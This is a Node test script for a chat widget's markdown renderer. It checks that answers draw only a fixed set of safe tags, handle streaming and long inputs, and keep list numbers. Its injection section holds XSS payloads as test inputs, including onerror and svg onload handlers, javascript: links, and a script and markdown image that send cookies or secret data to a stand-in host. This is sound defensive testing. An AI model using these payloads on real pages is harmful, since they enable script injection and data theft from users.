#!/usr/bin/env node
'use strict';
/**
 * How an answer's words are drawn (part 1b, mathis.js mdTree / mdDraw).
 *
 * Run: node scripts/test-mathis-render.js
 *
 * Pure node: no browser, no database, no model. The MD RENDER block is lifted
 * out of mathis.js and run against a small stand-in document that records
 * every element made and refuses innerHTML outright, so:
 *   - words planted to make a picture, a link or a script ("<img src=x
 *     onerror=...>", "[x](javascript:...)", "![a](https://...)") come out as
 *     their words, and no element outside the fixed list is ever made;
 *   - a stray markdown table becomes plain lines without its pipes;
 *   - a half-finished ** (the answer still arriving) shows as typed until it
 *     closes;
 *   - lists inside lists, headings, quotes and code come out as the fixed tags;
 *   - Copy (mdPlain) gives plain words, and a plain sentence unchanged;
 *   - nothing a model could write makes the drawing slow, long runs of
 *     spaces inside a line included;
 *   - each list item keeps the number it was written with, on screen and
 *     in Copy, and a long number is never cut off;
 *   - an empty table cell keeps its place, a backslash escapes any
 *     punctuation mark, "41." alone is not a list, and the characters that
 *     turn text around are taken out;
 *   - the server's copy of the same lines (api/lib/mathis-md.js) is byte
 *     for byte the widget's, and its plain sink (for a page that draws no
 *     markdown) gives plain words, streamed or whole.
 * The browser half (live, reopened and shared answers on a real page) is
 * scripts/test-mathis-render-browser.js.
 */

const fs = require('fs');
const path = require('path');
const vm = require('vm');

const root = p => path.join(__dirname, '..', p);
let passed = 0, failed = 0;
function assert(name, cond, detail) {
  if (cond) { passed++; console.log(`  ✓ ${name}`); }
  else { failed++; console.log(`  ✗ ${name}${detail ? `  — ${typeof detail === 'string' ? detail : JSON.stringify(detail)}` : ''}`); }
}

const widget = fs.readFileSync(root('mathis.js'), 'utf8');
const begin = widget.indexOf('MD RENDER begin');
const end = widget.indexOf('MD RENDER end');
if (begin < 0 || end < 0 || end < begin) {
  console.log('  ✗ mathis.js has an MD RENDER block (begin … end)');
  console.log(`\n0 passed, 1 failed`);
  process.exit(1);
}
const block = widget.slice(widget.lastIndexOf('\n', begin) + 1, widget.indexOf('\n', end) + 1);

// ── A stand-in document ───────────────────────────────────────────────────
// Elements keep their children; textContent set empties them; innerHTML,
// outerHTML, insertAdjacentHTML and document.write throw. Every tag and
// attribute made is recorded.
const made = { tags: [], attrs: [] };
function Text(v) { this.nodeType = 3; this.data = String(v); }
Object.defineProperty(Text.prototype, 'textContent', { get() { return this.data; } });
function El(tag) {
  this.nodeType = 1; this.tagName = String(tag).toUpperCase(); this.childNodes = []; this.attributes = {};
  const cls = new Set();
  this.classList = { add: c => cls.add(c), contains: c => cls.has(c), toString: () => [...cls].join(' ') };
}
El.prototype.appendChild = function (n) { this.childNodes.push(n); return n; };
El.prototype.setAttribute = function (k, v) { made.attrs.push([this.tagName, k, v]); this.attributes[k] = String(v); };
Object.defineProperty(El.prototype, 'textContent', {
  get() { return this.childNodes.map(c => c.textContent).join(''); },
  set(v) { this.childNodes = v === '' || v == null ? [] : [new Text(v)]; },
});
for (const k of ['innerHTML', 'outerHTML']) {
  Object.defineProperty(El.prototype, k, { get() { throw new Error(`${k} read`); }, set() { throw new Error(`${k} written`); } });
}
El.prototype.insertAdjacentHTML = () => { throw new Error('insertAdjacentHTML'); };
const document = {
  createElement: t => { made.tags.push(String(t).toLowerCase()); return new El(t); },
  createTextNode: v => new Text(v),
  write: () => { throw new Error('document.write'); },
};

const ctx = vm.createContext({ document });
vm.runInContext(`${block}\nthis.mdTree = mdTree; this.mdDraw = mdDraw; this.mdPlain = mdPlain; this.drawAnswer = drawAnswer; this.MD_TAGS = MD_TAGS;`, ctx);
const { mdTree, mdDraw, mdPlain, drawAnswer } = ctx;
const ALLOWED = ['p', 'h3', 'h4', 'strong', 'em', 'ul', 'ol', 'li', 'blockquote', 'code', 'pre', 'hr', 'br'];

// The drawn element as a short string: <tag>children</tag>, text as itself.
function shape(n) {
  if (n.nodeType === 3) return n.data;
  const t = n.tagName.toLowerCase();
  const a = (n.attributes.start ? ` start=${n.attributes.start}` : '') + (n.attributes.value ? ` value=${n.attributes.value}` : '')
    + (n.classList.contains('mathis-ol-wide') ? ' wide' : '');
  return `<${t}${a}>${n.childNodes.map(shape).join('')}</${t}>`;
}
function draw(text) {
  made.tags.length = 0; made.attrs.length = 0;
  const el = new El('div');
  drawAnswer(el, text);
  return { el, html: el.childNodes.map(shape).join(''), tags: made.tags.slice(), attrs: made.attrs.slice(), text: el.textContent };
}
const onlyAllowed = d => d.tags.every(t => ALLOWED.includes(t));

console.log('\nWords planted to make a picture, a link or a script stay words');
{
  const img = draw('<img src=x onerror=alert(1)>');
  assert('"<img src=x onerror=alert(1)>" is one paragraph of its own text, no img',
    img.html === '<p><img src=x onerror=alert(1)></p>' && img.tags.join() === 'p' && img.text === '<img src=x onerror=alert(1)>', img);
  const scr = draw('Before <script>fetch("https://elsewhere/?d="+document.cookie)</script> after');
  assert('  a <script> is text too, nothing but a p made', scr.tags.join() === 'p' && scr.text.includes('<script>'), scr.tags);
  const js = draw('[x](javascript:alert(1))');
  assert('"[x](javascript:…)" draws as "x": no a, and the address is gone',
    js.html === '<p>x</p>' && !js.tags.includes('a') && !/javascript/.test(js.text), js.html);
  const out = draw('See [the report](https://elsewhere.example/?q=SECRET-FIGURES) now.');
  assert('"[x](https://elsewhere/?q=…)" draws its words only: no a, no address, nothing sent anywhere',
    out.html === '<p>See the report now.</p>' && !/elsewhere|SECRET/.test(out.text) && !out.tags.includes('a'), out.html);
  const pic = draw('![a](https://elsewhere.example/p.png?d=SECRET)');
  assert('"![a](https://…)" draws "a": no img, no address', pic.html === '<p>a</p>' && !pic.tags.includes('img') && !/SECRET/.test(pic.text), pic.html);
  const ref = draw('[x][1]\n\n[1]: https://elsewhere.example/?q=1');
  assert('  a reference-style link stays its typed text: no a', !ref.tags.includes('a') && onlyAllowed(ref), ref.html);
  const bare = draw('The file is at https://elsewhere.example/a?b=1 for now.');
  assert('  a bare address is plain text, no a', bare.html === '<p>The file is at https://elsewhere.example/a?b=1 for now.</p>', bare.html);
  const nested = draw('**[bold link](https://e.example/)** and *![pic](https://e.example/x.png)*');
  assert('  inside bold and italic too', nested.html === '<p><strong>bold link</strong> and <em>pic</em></p>', nested.html);
  const auto = draw('<https://elsewhere.example/> and <a href="https://e.example">x</a>');
  assert('  an autolink and an <a> tag are typed text', auto.tags.join() === 'p' && auto.text.includes('<a href='), auto.html);
  const all = draw([
    '# Heading <img src=x onerror=1>',
    '<iframe src="https://elsewhere.example"></iframe>',
    '- [x](javascript:alert(1))',
    '- ![a](https://elsewhere.example/p.png)',
    '> <svg onload=alert(1)>',
    '`<style>body{display:none}</style>`',
    '```html',
    '<form action="https://elsewhere.example"><input name=p></form>',
    '```',
    '| <img src=x> | [y](https://e.example) |',
    '|---|---|',
  ].join('\n'));
  assert('a reply full of injection tries makes only the fixed tags, and no attribute but none',
    onlyAllowed(all) && all.attrs.length === 0 && !/javascript|elsewhere\.example\/p\.png/.test(all.text), { tags: all.tags, attrs: all.attrs });
}

console.log('\nA stray markdown table is plain lines without its pipes');
{
  const one = draw('|a|b|');
  assert('"|a|b|" becomes the line "a · b", no pipes', one.html === '<p>a · b</p>' && !one.text.includes('|'), one.html);
  const t = draw('Here they are:\n\n| Job | Tons |\n|:---|---:|\n| Sample Field Job A | 120 |\n| Sample Field Job B | 80 |\n\nThat is all.');
  assert('  a whole table: one line a row, its dash row dropped, no pipes, words before and after kept',
    t.html === '<p>Here they are:</p><p>Job · Tons<br></br>Sample Field Job A · 120<br></br>Sample Field Job B · 80</p><p>That is all.</p>'
      && !/\||---/.test(t.text), t.html);
  const bare = draw('Job | Tons\n--- | ---\nSample Field Job A | 120');
  assert('  one written without the outer pipes too', bare.html === '<p>Job · Tons<br></br>Sample Field Job A · 120</p>', bare.html);
  const esc = draw('| a \\| b | c |');
  assert('  an escaped pipe inside a cell stays as a character of it', esc.html === '<p>a | b · c</p>', esc.html);
  const prose = draw('Either this | or that, said once.');
  assert('  a sentence with one pipe in it is left alone', prose.html === '<p>Either this | or that, said once.</p>', prose.html);
  assert('  and nothing a table could make (table, tr, td) is ever made', !['table', 'thead', 'tbody', 'tr', 'td', 'th'].some(x => t.tags.includes(x)));
}

console.log('\nThe answer still arriving: redrawn whole, a half-finished mark shown as typed');
{
  const full = 'The **total is 12** jobs, and *one* is late.';
  const frames = [];
  for (let i = 1; i <= full.length; i++) frames.push(draw(full.slice(0, i)).html);
  const mid = draw('The **total is 1');
  assert('mid-stream "The **total is 1": the ** shows as typed, no strong yet',
    mid.html === '<p>The **total is 1</p>' && !mid.tags.includes('strong'), mid.html);
  const closing = draw('The **total is 12*');
  assert('  one * of the closing two: still typed', closing.html === '<p>The **total is 12*</p>', closing.html);
  assert('  closed: bold, the marks gone', frames[frames.length - 1] === '<p>The <strong>total is 12</strong> jobs, and <em>one</em> is late.</p>', frames[frames.length - 1]);
  assert('  every frame only the fixed tags, and each a whole redraw (the same element, emptied first)',
    frames.every(f => !/<(?!\/?(p|strong|em)>)/.test(f)), frames.find(f => /<(?!\/?(p|strong|em)>)/.test(f)));
  const el = new El('div');
  drawAnswer(el, 'first **draw**');
  drawAnswer(el, 'second');
  assert('  drawing again replaces what was there', shape(el) === '<div><p>second</p></div>' && el.classList.contains('mathis-md'), shape(el));
  const list = draw('Three jobs:\n\n- Sample Field Job A\n- Sample');
  assert('  a list half-way through draws the items so far', list.html === '<p>Three jobs:</p><ul><li>Sample Field Job A</li><li>Sample</li></ul>', list.html);
  const code = draw('Run `npm te');
  assert('  an open ` shows as typed', code.html === '<p>Run `npm te</p>', code.html);
  const fence = draw('```\nline one');
  assert('  an open code fence draws what is in it so far', fence.html === '<pre><code>line one</code></pre>', fence.html);
}

console.log('\nLists, headings, quotes and code, as the fixed tags');
{
  const n = draw('- one\n- two\n  - two a\n    - two a i\n  - two b\n- three');
  assert('nested lists: a list inside the item above it, three deep',
    n.html === '<ul><li>one</li><li>two<ul><li>two a<ul><li>two a i</li></ul></li><li>two b</li></ul></li><li>three</li></ul>', n.html);
  const mixed = draw('1. Open the job\n2. Check:\n   - its orders\n   - its deliveries\n3. Done');
  assert('  steps with bullets under one', mixed.html === '<ol><li>Open the job</li><li>Check:<ul><li>its orders</li><li>its deliveries</li></ul></li><li>Done</li></ol>', mixed.html);
  const start = draw('3. third\n4. fourth');
  assert('  an ordered list that starts at 3 keeps its number (start, the only attribute set where the numbers count up)',
    start.html === '<ol start=3><li>third</li><li>fourth</li></ol>' && start.attrs.length === 1 && start.attrs[0][1] === 'start', start);
  const gap = draw('- a\n\n- b\n\nAfter.');
  assert('  a blank line between items keeps one list; a paragraph after ends it', gap.html === '<ul><li>a</li><li>b</li></ul><p>After.</p>', gap.html);
  const cont = draw('- first line\n  more of it\n- next');
  assert('  a line under an item continues it', cont.html === '<ul><li>first line<br></br>more of it</li><li>next</li></ul>', cont.html);
  const switchKind = draw('- a\n1. b');
  assert('  another kind of list at the same place starts a new list', switchKind.html === '<ul><li>a</li></ul><ol><li>b</li></ol>', switchKind.html);
  const heads = draw('# Big\n## Also big\n### Small\n#### Smaller\n#NoSpace');
  assert('headings drawn small: # and ## as h3, ### and deeper as h4; "#NoSpace" is text',
    heads.html === '<h3>Big</h3><h3>Also big</h3><h4>Small</h4><h4>Smaller</h4><p>#NoSpace</p>', heads.html);
  const q = draw('> The records show\n> 12 open jobs.\n\nAfter.');
  assert('a quote', q.html === '<blockquote><p>The records show<br></br>12 open jobs.</p></blockquote><p>After.</p>', q.html);
  const deep = draw('>'.repeat(60) + ' deep');
  const depth = (deep.html.match(/<blockquote>/g) || []).length;
  assert('  quotes inside quotes stop at a few deep', depth >= 1 && depth <= 8 && deep.text.includes('deep'), depth);
  const c = draw('Use `<b>bold</b>` and:\n\n```js\nconst a = "<img src=x>";\n```');
  assert('code: a span and a block, their words exactly as typed',
    c.html === '<p>Use <code><b>bold</b></code> and:</p><pre><code>const a = "<img src=x>";</code></pre>' && onlyAllowed(c), c.html);
  const hr = draw('Above\n\n---\n\nBelow');
  assert('a rule', hr.html === '<p>Above</p><hr></hr><p>Below</p>', hr.html);
  const br = draw('Line one\nLine two');
  assert('lines of a paragraph keep their breaks', br.html === '<p>Line one<br></br>Line two</p>', br.html);
  const esc = draw('\\*not italic\\* and \\# not a heading');
  assert('a backslash keeps a mark as a character', esc.html === '<p>*not italic* and # not a heading</p>', esc.html);
  const words = draw('snake_case_name, 5 * 3 * 2 and 2*3*4');
  assert('underscores inside words and arithmetic stars stay as typed', words.html === '<p>snake_case_name, 5 * 3 * 2 and 2*3*4</p>', words.html);
  const bi = draw('***both*** and __strong__ and _em_');
  assert('bold and italic together, and the underscore forms', bi.html === '<p><strong><em>both</em></strong> and <strong>strong</strong> and <em>em</em></p>', bi.html);
}

console.log('\nOnly the fixed tags, whatever the tree says');
{
  made.tags.length = 0;
  const el = new El('div');
  mdDraw([
    { t: 'a', c: [{ t: 'text', v: 'link words' }] },
    { t: 'img', v: 'pic words' },
    { t: 'script', c: [{ t: 'text', v: 'alert(1)' }] },
    { t: 'constructor', c: [] },
    { t: '__proto__', c: [] },
    { t: 'p', c: [{ t: 'iframe', c: [{ t: 'text', v: 'inner' }] }] },
    { t: 'ol', start: 'x" onclick="1', c: [{ t: 'li', c: [{ t: 'text', v: 'i' }] }] },
  ], el);
  assert('a tree naming a, img, script, iframe, or an Object key draws their words, no such element',
    made.tags.every(t => ALLOWED.includes(t)) && /link words/.test(el.textContent) && /pic words/.test(el.textContent) && /inner/.test(el.textContent),
    made.tags);
  assert('  and an ol start that is not a number is not set', !made.attrs.some(a => a[1] === 'start'), made.attrs);
  assert('the MD RENDER block never names innerHTML, outerHTML, insertAdjacentHTML or document.write',
    !/innerHTML|outerHTML|insertAdjacentHTML|document\.write/.test(block.replace(/\/\*[\s\S]*?\*\//g, '').replace(/\/\/[^\n]*/g, '')));
  assert('  and makes elements only with createElement, and text only with createTextNode',
    (block.match(/document\.(\w+)/g) || []).every(x => x === 'document.createElement' || x === 'document.createTextNode'), (block.match(/document\.(\w+)/g) || []).join());
  assert('MD_TAGS is the fixed list', JSON.stringify(Object.keys(ctx.MD_TAGS).sort()) === JSON.stringify(ALLOWED.slice().sort()), Object.keys(ctx.MD_TAGS));
}

console.log('\nCopy gives plain words');
{
  const plain = 'Those five jobs are projecting about $340,000 of profit.';
  assert('a plain sentence is copied exactly as it is', mdPlain(plain) === plain, mdPlain(plain));
  assert('  bold, italic, headings and code marks are taken out',
    mdPlain('### Open jobs\n**Sample Field Job A** is *late*; see `PO 12`.') === 'Open jobs\n\nSample Field Job A is late; see PO 12.', mdPlain('### Open jobs\n**Sample Field Job A** is *late*; see `PO 12`.'));
  assert('  lists keep "- " and "1." and their nesting',
    mdPlain('- one\n- two\n  - two a\n\n1. first\n2. second') === '- one\n- two\n  - two a\n\n1. first\n2. second', JSON.stringify(mdPlain('- one\n- two\n  - two a\n\n1. first\n2. second')));
  assert('  a link is its words, a table its lines',
    mdPlain('[the report](https://e.example/?q=1)\n\n| a | b |\n|---|---|\n| 1 | 2 |') === 'the report\n\na · b\n1 · 2', JSON.stringify(mdPlain('[the report](https://e.example/?q=1)\n\n| a | b |\n|---|---|\n| 1 | 2 |')));
  assert('  a half-open mark is copied as typed', mdPlain('The **total') === 'The **total');
  assert('  nothing for nothing', mdPlain('') === '' && mdPlain(null) === '' && mdPlain(undefined) === '');
}

console.log('\nNothing a model could write makes drawing slow');
{
  const cases = [
    // Lines under the one-line cap (8,000 characters), so the marks inside
    // them are really looked at.
    ['stars, line by line', ('*a'.repeat(3990) + '\n').repeat(8)],
    ['double stars, line by line', ('**a '.repeat(1990) + '\n').repeat(8)],
    ['underscores and stars mixed, line by line', ('_a*b**c__d'.repeat(790) + '\n').repeat(8)],
    ['brackets, line by line', ('[a]('.repeat(1990) + '\n').repeat(8)],
    ['backticks, line by line', ('`a``b'.repeat(1590) + '\n').repeat(8)],
    ['stars', '*a'.repeat(30000)],
    ['double stars', '**a '.repeat(20000)],
    ['underscores', '_a'.repeat(30000)],
    ['open brackets', '['.repeat(30000)],
    ['brackets and parens', '[a]('.repeat(15000)],
    ['backticks', '`'.repeat(10000) + 'x' + '`a'.repeat(10000)],
    ['pipes', '| a | b |\n'.repeat(6000)],
    ['pipe lines without a table', 'a | b\n'.repeat(6000)],
    ['list deeper and deeper', Array.from({ length: 600 }, (_, i) => ' '.repeat(i * 2) + '- x').join('\n')],
    ['quotes', '> '.repeat(5000) + 'x'],
    ['one long line', 'word '.repeat(30000)],
    ['many short lines', 'a\n'.repeat(40000)],
  ];
  for (const [name, text] of cases) {
    const t0 = Date.now();
    let ok = true, tree;
    try { tree = mdTree(text); drawAnswer(new El('div'), text); mdPlain(text); } catch (e) { ok = false; tree = e.message; }
    const ms = Date.now() - t0;
    assert(`  ${name} (${text.length.toLocaleString("en-US")} characters): drawn in ${ms} ms`, ok && ms < 5000, typeof tree === 'string' ? tree : `${ms} ms`);
  }
  const huge = 'x'.repeat(70000) + ' **tail**';
  const d = draw(huge);
  assert('  past 60,000 characters the rest is one plain paragraph, nothing lost', d.text.length === huge.length && d.text.endsWith('**tail**'), d.text.length);
}

console.log('\nLong runs of spaces inside a line draw and copy at once');
{
  // 30,000 spaces in a line, where a trim or a heading's pattern once
  // looked at every space from every space (seconds a draw, more a Copy).
  const SP = ' '.repeat(30000);
  for (const [name, text] of [
    ['a paragraph', 'Sample Field Job A' + SP + 'is late.'],
    ['a heading', '# Sample Field Job A' + SP + 'is late.'],
    ['a heading closed with #', '## Sample Field Job A' + SP + 'is late. ##'],
    ['a list item', '- Sample Field Job A' + SP + 'is late.'],
    ['a numbered item', '12. Sample Field Job A' + SP + 'is late.'],
    ['a quote', '> Sample Field Job A' + SP + 'is late.'],
    ['a table cell', '| Sample Field Job A' + SP + 'x | 3 |'],
    ['a code block of blank-looking lines', '```\n' + '   \n'.repeat(8000) + 'x\n```'],
  ]) {
    const t0 = Date.now();
    let ok = true, got = '';
    try { drawAnswer(new El('div'), text); got = mdPlain(text); } catch (e) { ok = false; got = e.message; }
    const ms = Date.now() - t0;
    assert(`  ${name} with 30,000 spaces in it: drawn and copied in ${ms} ms (under 200)`, ok && ms < 200, typeof got === 'string' && !ok ? got : `${ms} ms`);
  }
  const words = draw('# Sample Field Job A' + ' '.repeat(40) + 'is late.  ##');
  assert('  a heading\'s words are still its words, its closing marks gone', words.html === '<h3>Sample Field Job A' + ' '.repeat(40) + 'is late.</h3>', words.html);
}

console.log('\nEach list item keeps its own number');
{
  const jobs = draw('1042. Sample Field Job A\n1187. Sample Field Job B');
  assert('"1042." then "1187.": each item shows its own number (value), not 1042 and 1043',
    jobs.html === '<ol start=1042 wide><li value=1042>Sample Field Job A</li><li value=1187>Sample Field Job B</li></ol>', jobs.html);
  assert('  and Copy gives them as written', mdPlain('1042. Sample Field Job A\n1187. Sample Field Job B') === '1042. Sample Field Job A\n1187. Sample Field Job B',
    JSON.stringify(mdPlain('1042. Sample Field Job A\n1187. Sample Field Job B')));
  const years = draw('2025. 41,250 tons\n2027. 38,100 tons');
  assert('  "2025." and "2027." too: 2025 and 2027, never 2026', /<li value=2025>41,250 tons<\/li><li value=2027>38,100 tons<\/li>/.test(years.html)
    && mdPlain('2025. 41,250 tons\n2027. 38,100 tons') === '2025. 41,250 tons\n2027. 38,100 tons', years.html);
  const gap = draw('2. two\n5. five\n9. nine');
  assert('  small numbers that skip keep theirs as well', gap.html === '<ol start=2><li value=2>two</li><li value=5>five</li><li value=9>nine</li></ol>', gap.html);
  const count = draw('1. one\n2. two\n3. three');
  assert('  numbers that count up need nothing set on an item', count.html === '<ol><li>one</li><li>two</li><li>three</li></ol>' && count.attrs.length === 0, count);
  const same = draw('1. one\n1. two\n1. three');
  assert('  "1." three times (a common way to write steps): 1, 1, 1 as written, and copied so',
    same.html === '<ol><li value=1>one</li><li value=1>two</li><li value=1>three</li></ol>' && mdPlain('1. one\n1. two\n1. three') === '1. one\n1. two\n1. three', same.html);
  assert('  a number of three digits or more marks the list wide (its numbers inside the text, never cut off)',
    /<ol start=1042 wide>/.test(jobs.html) && !/wide/.test(draw('1. a\n12. b').html)
      && /\.mathis-md ol\.mathis-ol-wide\{padding-left:0;list-style-position:inside\}/.test(widget), draw('1. a\n12. b').html);
  assert('  value and start are set only from the digits written, never from words',
    [...jobs.attrs, ...gap.attrs].every(a => (a[0] === 'OL' && a[1] === 'start' || a[0] === 'LI' && a[1] === 'value') && /^\d{1,9}$/.test(a[2])), jobs.attrs.concat(gap.attrs));
}

console.log('\nEmpty cells, escapes, a number alone, and characters that turn text around');
{
  const t = draw('| Job | Tons | Loads |\n|---|---|---|\n| Sample Field Job A |  | 38 |');
  assert('an empty cell keeps its place: "Sample Field Job A · — · 38", not "… · 38" under Tons',
    t.html === '<p>Job · Tons · Loads<br></br>Sample Field Job A · \u2014 · 38</p>', t.html);
  assert('  Copy the same', mdPlain('| Job | Tons | Loads |\n|---|---|---|\n| Sample Field Job A |  | 38 |') === 'Job · Tons · Loads\nSample Field Job A · \u2014 · 38');
  const esc = draw('It was \\$41,250, 12\\% over, \\~ about, a\\@b and \\&c.');
  assert('a backslash escapes every punctuation mark ("\\$41,250" shows $41,250)',
    esc.html === '<p>It was $41,250, 12% over, ~ about, a@b and &c.</p>' && mdPlain('\\$41,250') === '$41,250', esc.html);
  assert('  and stays before a letter or a digit', draw('C:\\Users and \\5').html === '<p>C:\\Users and \\5</p>', draw('C:\\Users and \\5').html);
  const alone = draw('41.');
  assert('"41." alone (an answer still arriving) is text, not an empty list', alone.html === '<p>41.</p>' && !alone.tags.includes('ol'), alone.html);
  assert('  "41.5 tons" after it too', draw('41.5 tons').html === '<p>41.5 tons</p>');
  assert('  and "1." with nothing after it', draw('Steps:\n\n1.').html === '<p>Steps:</p><p>1.</p>', draw('Steps:\n\n1.').html);
  const para = draw('The trucks hauled for\n2. shifts on Monday.');
  assert('a line starting "2." inside a paragraph goes on with it (only "1." starts a list there)',
    para.html === '<p>The trucks hauled for<br></br>2. shifts on Monday.</p>', para.html);
  assert('  "1." still starts one', draw('Steps:\n1. Open the job').html === '<p>Steps:</p><ol><li>Open the job</li></ol>', draw('Steps:\n1. Open the job').html);
  const bidi = draw('Sample\u202eFIGURE\u202c Job \u2066A\u2069 and \u202aB\u202d');
  assert('characters that turn text around (U+202A to U+202E, U+2066 to U+2069) are taken out, on screen and in Copy',
    bidi.text === 'SampleFIGURE Job A and B' && mdPlain('x\u202ey\u2067z') === 'xyz', JSON.stringify(bidi.text));
}

console.log('\nThe server\'s copy of the same lines, and its plain words');
{
  const md = require(root('api/lib/mathis-md.js'));
  const between = s => {
    const a = s.indexOf('/* \u2500\u2500 MD WORDS begin'), b = s.indexOf('/* \u2500\u2500 MD WORDS end');
    return a < 0 || b < a ? null : s.slice(s.lastIndexOf('\n', a) + 1, s.indexOf('\n', b) + 1);
  };
  const w = between(widget), srv = between(fs.readFileSync(root('api/lib/mathis-md.js'), 'utf8'));
  assert('api/lib/mathis-md.js holds the widget\'s MD WORDS lines byte for byte', w && srv && w === srv && w.length > 5000, w && srv ? `${w.length} vs ${srv.length}` : 'missing');
  assert('  so the server gives the same plain words as Copy',
    ['### Open jobs\n**Sample Field Job A** is *late*.', '1042. a\n1187. b', '| a |  | c |', 'plain words.'].every(x => md.plainWords(x) === mdPlain(x)));
  // The plain sink: what a page that draws no markdown is sent.
  const got = [];
  const sink = { text: t => got.push(['text', t]), step: x => got.push(['step', x]), done: x => got.push(['done', x]), error: x => got.push(['error', x]), figures: x => got.push(['figures', x]) };
  const plain = md.plainSink(sink);
  const answer = '### What to check\nThere are **3** jobs in progress:\n\n- one\n- two\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```\n# not a head\n```\nPlain words here.';
  for (const ch of answer) plain.text(ch);
  plain.step({ label: 'Reading' });
  plain.done({ ok: true });
  const text = got.filter(g => g[0] === 'text').map(g => g[1]).join('');
  assert('the plain sink, fed one character at a time: no marks reach the page',
    text === 'What to check\nThere are 3 jobs in progress:\n\n- one\n- two\n\na · b\n1 · 2\n\n# not a head\nPlain words here.', JSON.stringify(text));
  assert('  what is not words passes as it was, the words flushed before done', got.some(g => g[0] === 'step') && got[got.length - 1][0] === 'done'
    && got.findIndex(g => g[0] === 'done') > got.map(g => g[0]).lastIndexOf('text'), got.map(g => g[0]).join());
  const lines = [];
  const p2 = md.plainStream(t => lines.push(t));
  p2.push('A line with no marks goes out at once');
  const early = lines.join('');
  p2.push(' and the rest.\n');
  p2.end();
  assert('  a line with no marks is sent as it comes (the words keep streaming)', early.length > 0 && lines.join('') === 'A line with no marks goes out at once and the rest.\n', JSON.stringify(lines));
  const num = [];
  const p3 = md.plainStream(t => num.push(t));
  for (const ch of '41.5 tons, then\n1) first') p3.push(ch);
  p3.end();
  assert('  "41." then "5 tons" stays 41.5 tons; "1)" becomes "1."', num.join('') === '41.5 tons, then\n1. first', JSON.stringify(num.join('')));
  const wrapped = md.plainSink({ text() {}, done() {}, custom: () => 'kept' });
  assert('  the sink keeps every other method of the one it wraps, and says it is plain', wrapped.custom() === 'kept' && wrapped.plain === true);
}

console.log('\nThe widget draws every answer through it');
{
  const RS = widget.slice(widget.indexOf('function readStream'), widget.indexOf('function readStream') + 20000);
  const textFrame = RS.slice(RS.indexOf("ev === 'text'"), RS.indexOf("ev === 'figures'"));
  assert('the live answer is drawn whole from the words so far, once for all the pieces a network read brought (not once a piece)',
    /answerText \+= data\.text;/.test(textFrame) && !/drawAnswer/.test(textFrame) && !/answerEl\.textContent \+= data\.text/.test(widget)
      && /drawAnswer\(answerEl, answerText\);/.test(RS) && /for \(var i = 0; i < parts\.length; i\+\+\) frame\(parts\[i\]\);\s*drawWords\(false\);/.test(RS), textFrame);
  assert('  a long answer that takes a while to draw waits a few of its own drawing times, and the last words are always drawn',
    /drawCost > 12 && now - drawnAt < drawCost \* 4/.test(RS) && /setTimeout\(function \(\) \{ drawLater = null; drawWords\(false\); \}/.test(RS)
      && /if \(res\.done\) \{\s*if \(buf\.trim\(\)\) frame\(buf\);\s*drawWords\(true\);/.test(RS) && /function \(err\) \{[^}]*drawWords\(true\);\s*throw err;/.test(RS));
  assert('  an answer that comes whole (JSON) too', /drawAnswer\(answerSlot\(\), answer\)/.test(widget) && !/answerSlot\(\)\.textContent = answer/.test(widget));
  assert('  a conversation opened again draws its answers, its questions as typed', /if \(!mine\) drawAnswer\(el, m\.content\);/.test(widget));
  assert('  a shared view draws its answers', /if \(m\.role !== 'user'\) drawAnswer\(el, m\.content\);/.test(widget));
  assert('  Copy copies the plain words, worked out when it is pressed (not for every answer on screen)',
    /copyButton\(function \(\) \{ return mdPlain\(snap\.answer\); \}\)/.test(widget) && !/copyButton\(snap\.answer\)/.test(widget) && !/copyButton\(mdPlain\(/.test(widget)
      && /typeof text === 'function' \? text\(\) : text/.test(widget));
  assert('  and the widget claims "markdown", which the server knows',
    /var RENDERS = \[[^\]]*'markdown'[^\]]*\];/.test(widget) && require(root('api/lib/mathis-tools.js')).RENDER_CAPS.includes('markdown'));
  assert('  drawn answers lose pre-wrap and get quiet styles, in the panel and on the white page',
    /\.mathis-msg\.it\.mathis-md\{white-space:normal;overflow-wrap:anywhere\}/.test(widget)
      && /#mathis-module \.mathis-md code/.test(fs.readFileSync(root('mathis.html'), 'utf8')));
  // The server sends an answer's marks only to a page that says it draws
  // them (md=1); any other read gets the plain words.
  const page = fs.readFileSync(root('mathis.html'), 'utf8');
  const reads = (text, re) => (text.match(re) || []);
  const idReads = reads(page, /moduleApi\('\?id=' \+ encodeURIComponent\(id\)[^)]*\)(?:, \{ method: '(\w+)' \})?/g);
  const sharedReads = reads(page, /moduleApi\('\?shared=' \+ encodeURIComponent\([^)]*\)[^)]*\)/g);
  assert('  every read of an answer says it draws marks (md=1): the page\'s opened chat and its three shared views, the small window\'s earlier words and "Get the answer"',
    idReads.filter(x => !/DELETE/.test(x)).length === 1 && idReads.filter(x => !/DELETE/.test(x)).every(x => /\+ '&md=1'/.test(x))
      && sharedReads.length === 3 && sharedReads.every(x => /\+ '&md=1'/.test(x))
      && reads(widget, /'\/api\/ai\/mathis-module\?id=' \+ encodeURIComponent\([^)]*\) \+ '&md=1'/g).length === 2
      && reads(widget, /mathis-module\?id=/g).length === 2, { idReads, sharedReads });
  assert('  never purple in the styles it adds', !/purple|#a855f7|#8b5cf6|#7c3aed|#9333ea/i.test(block + widget.slice(widget.indexOf("'.mathis-msg.it.mathis-md"), widget.indexOf("'.mathis-md>:first-child"))));
}

console.log(`\n${passed} passed, ${failed} failed`);
process.exit(failed ? 1 : 0);
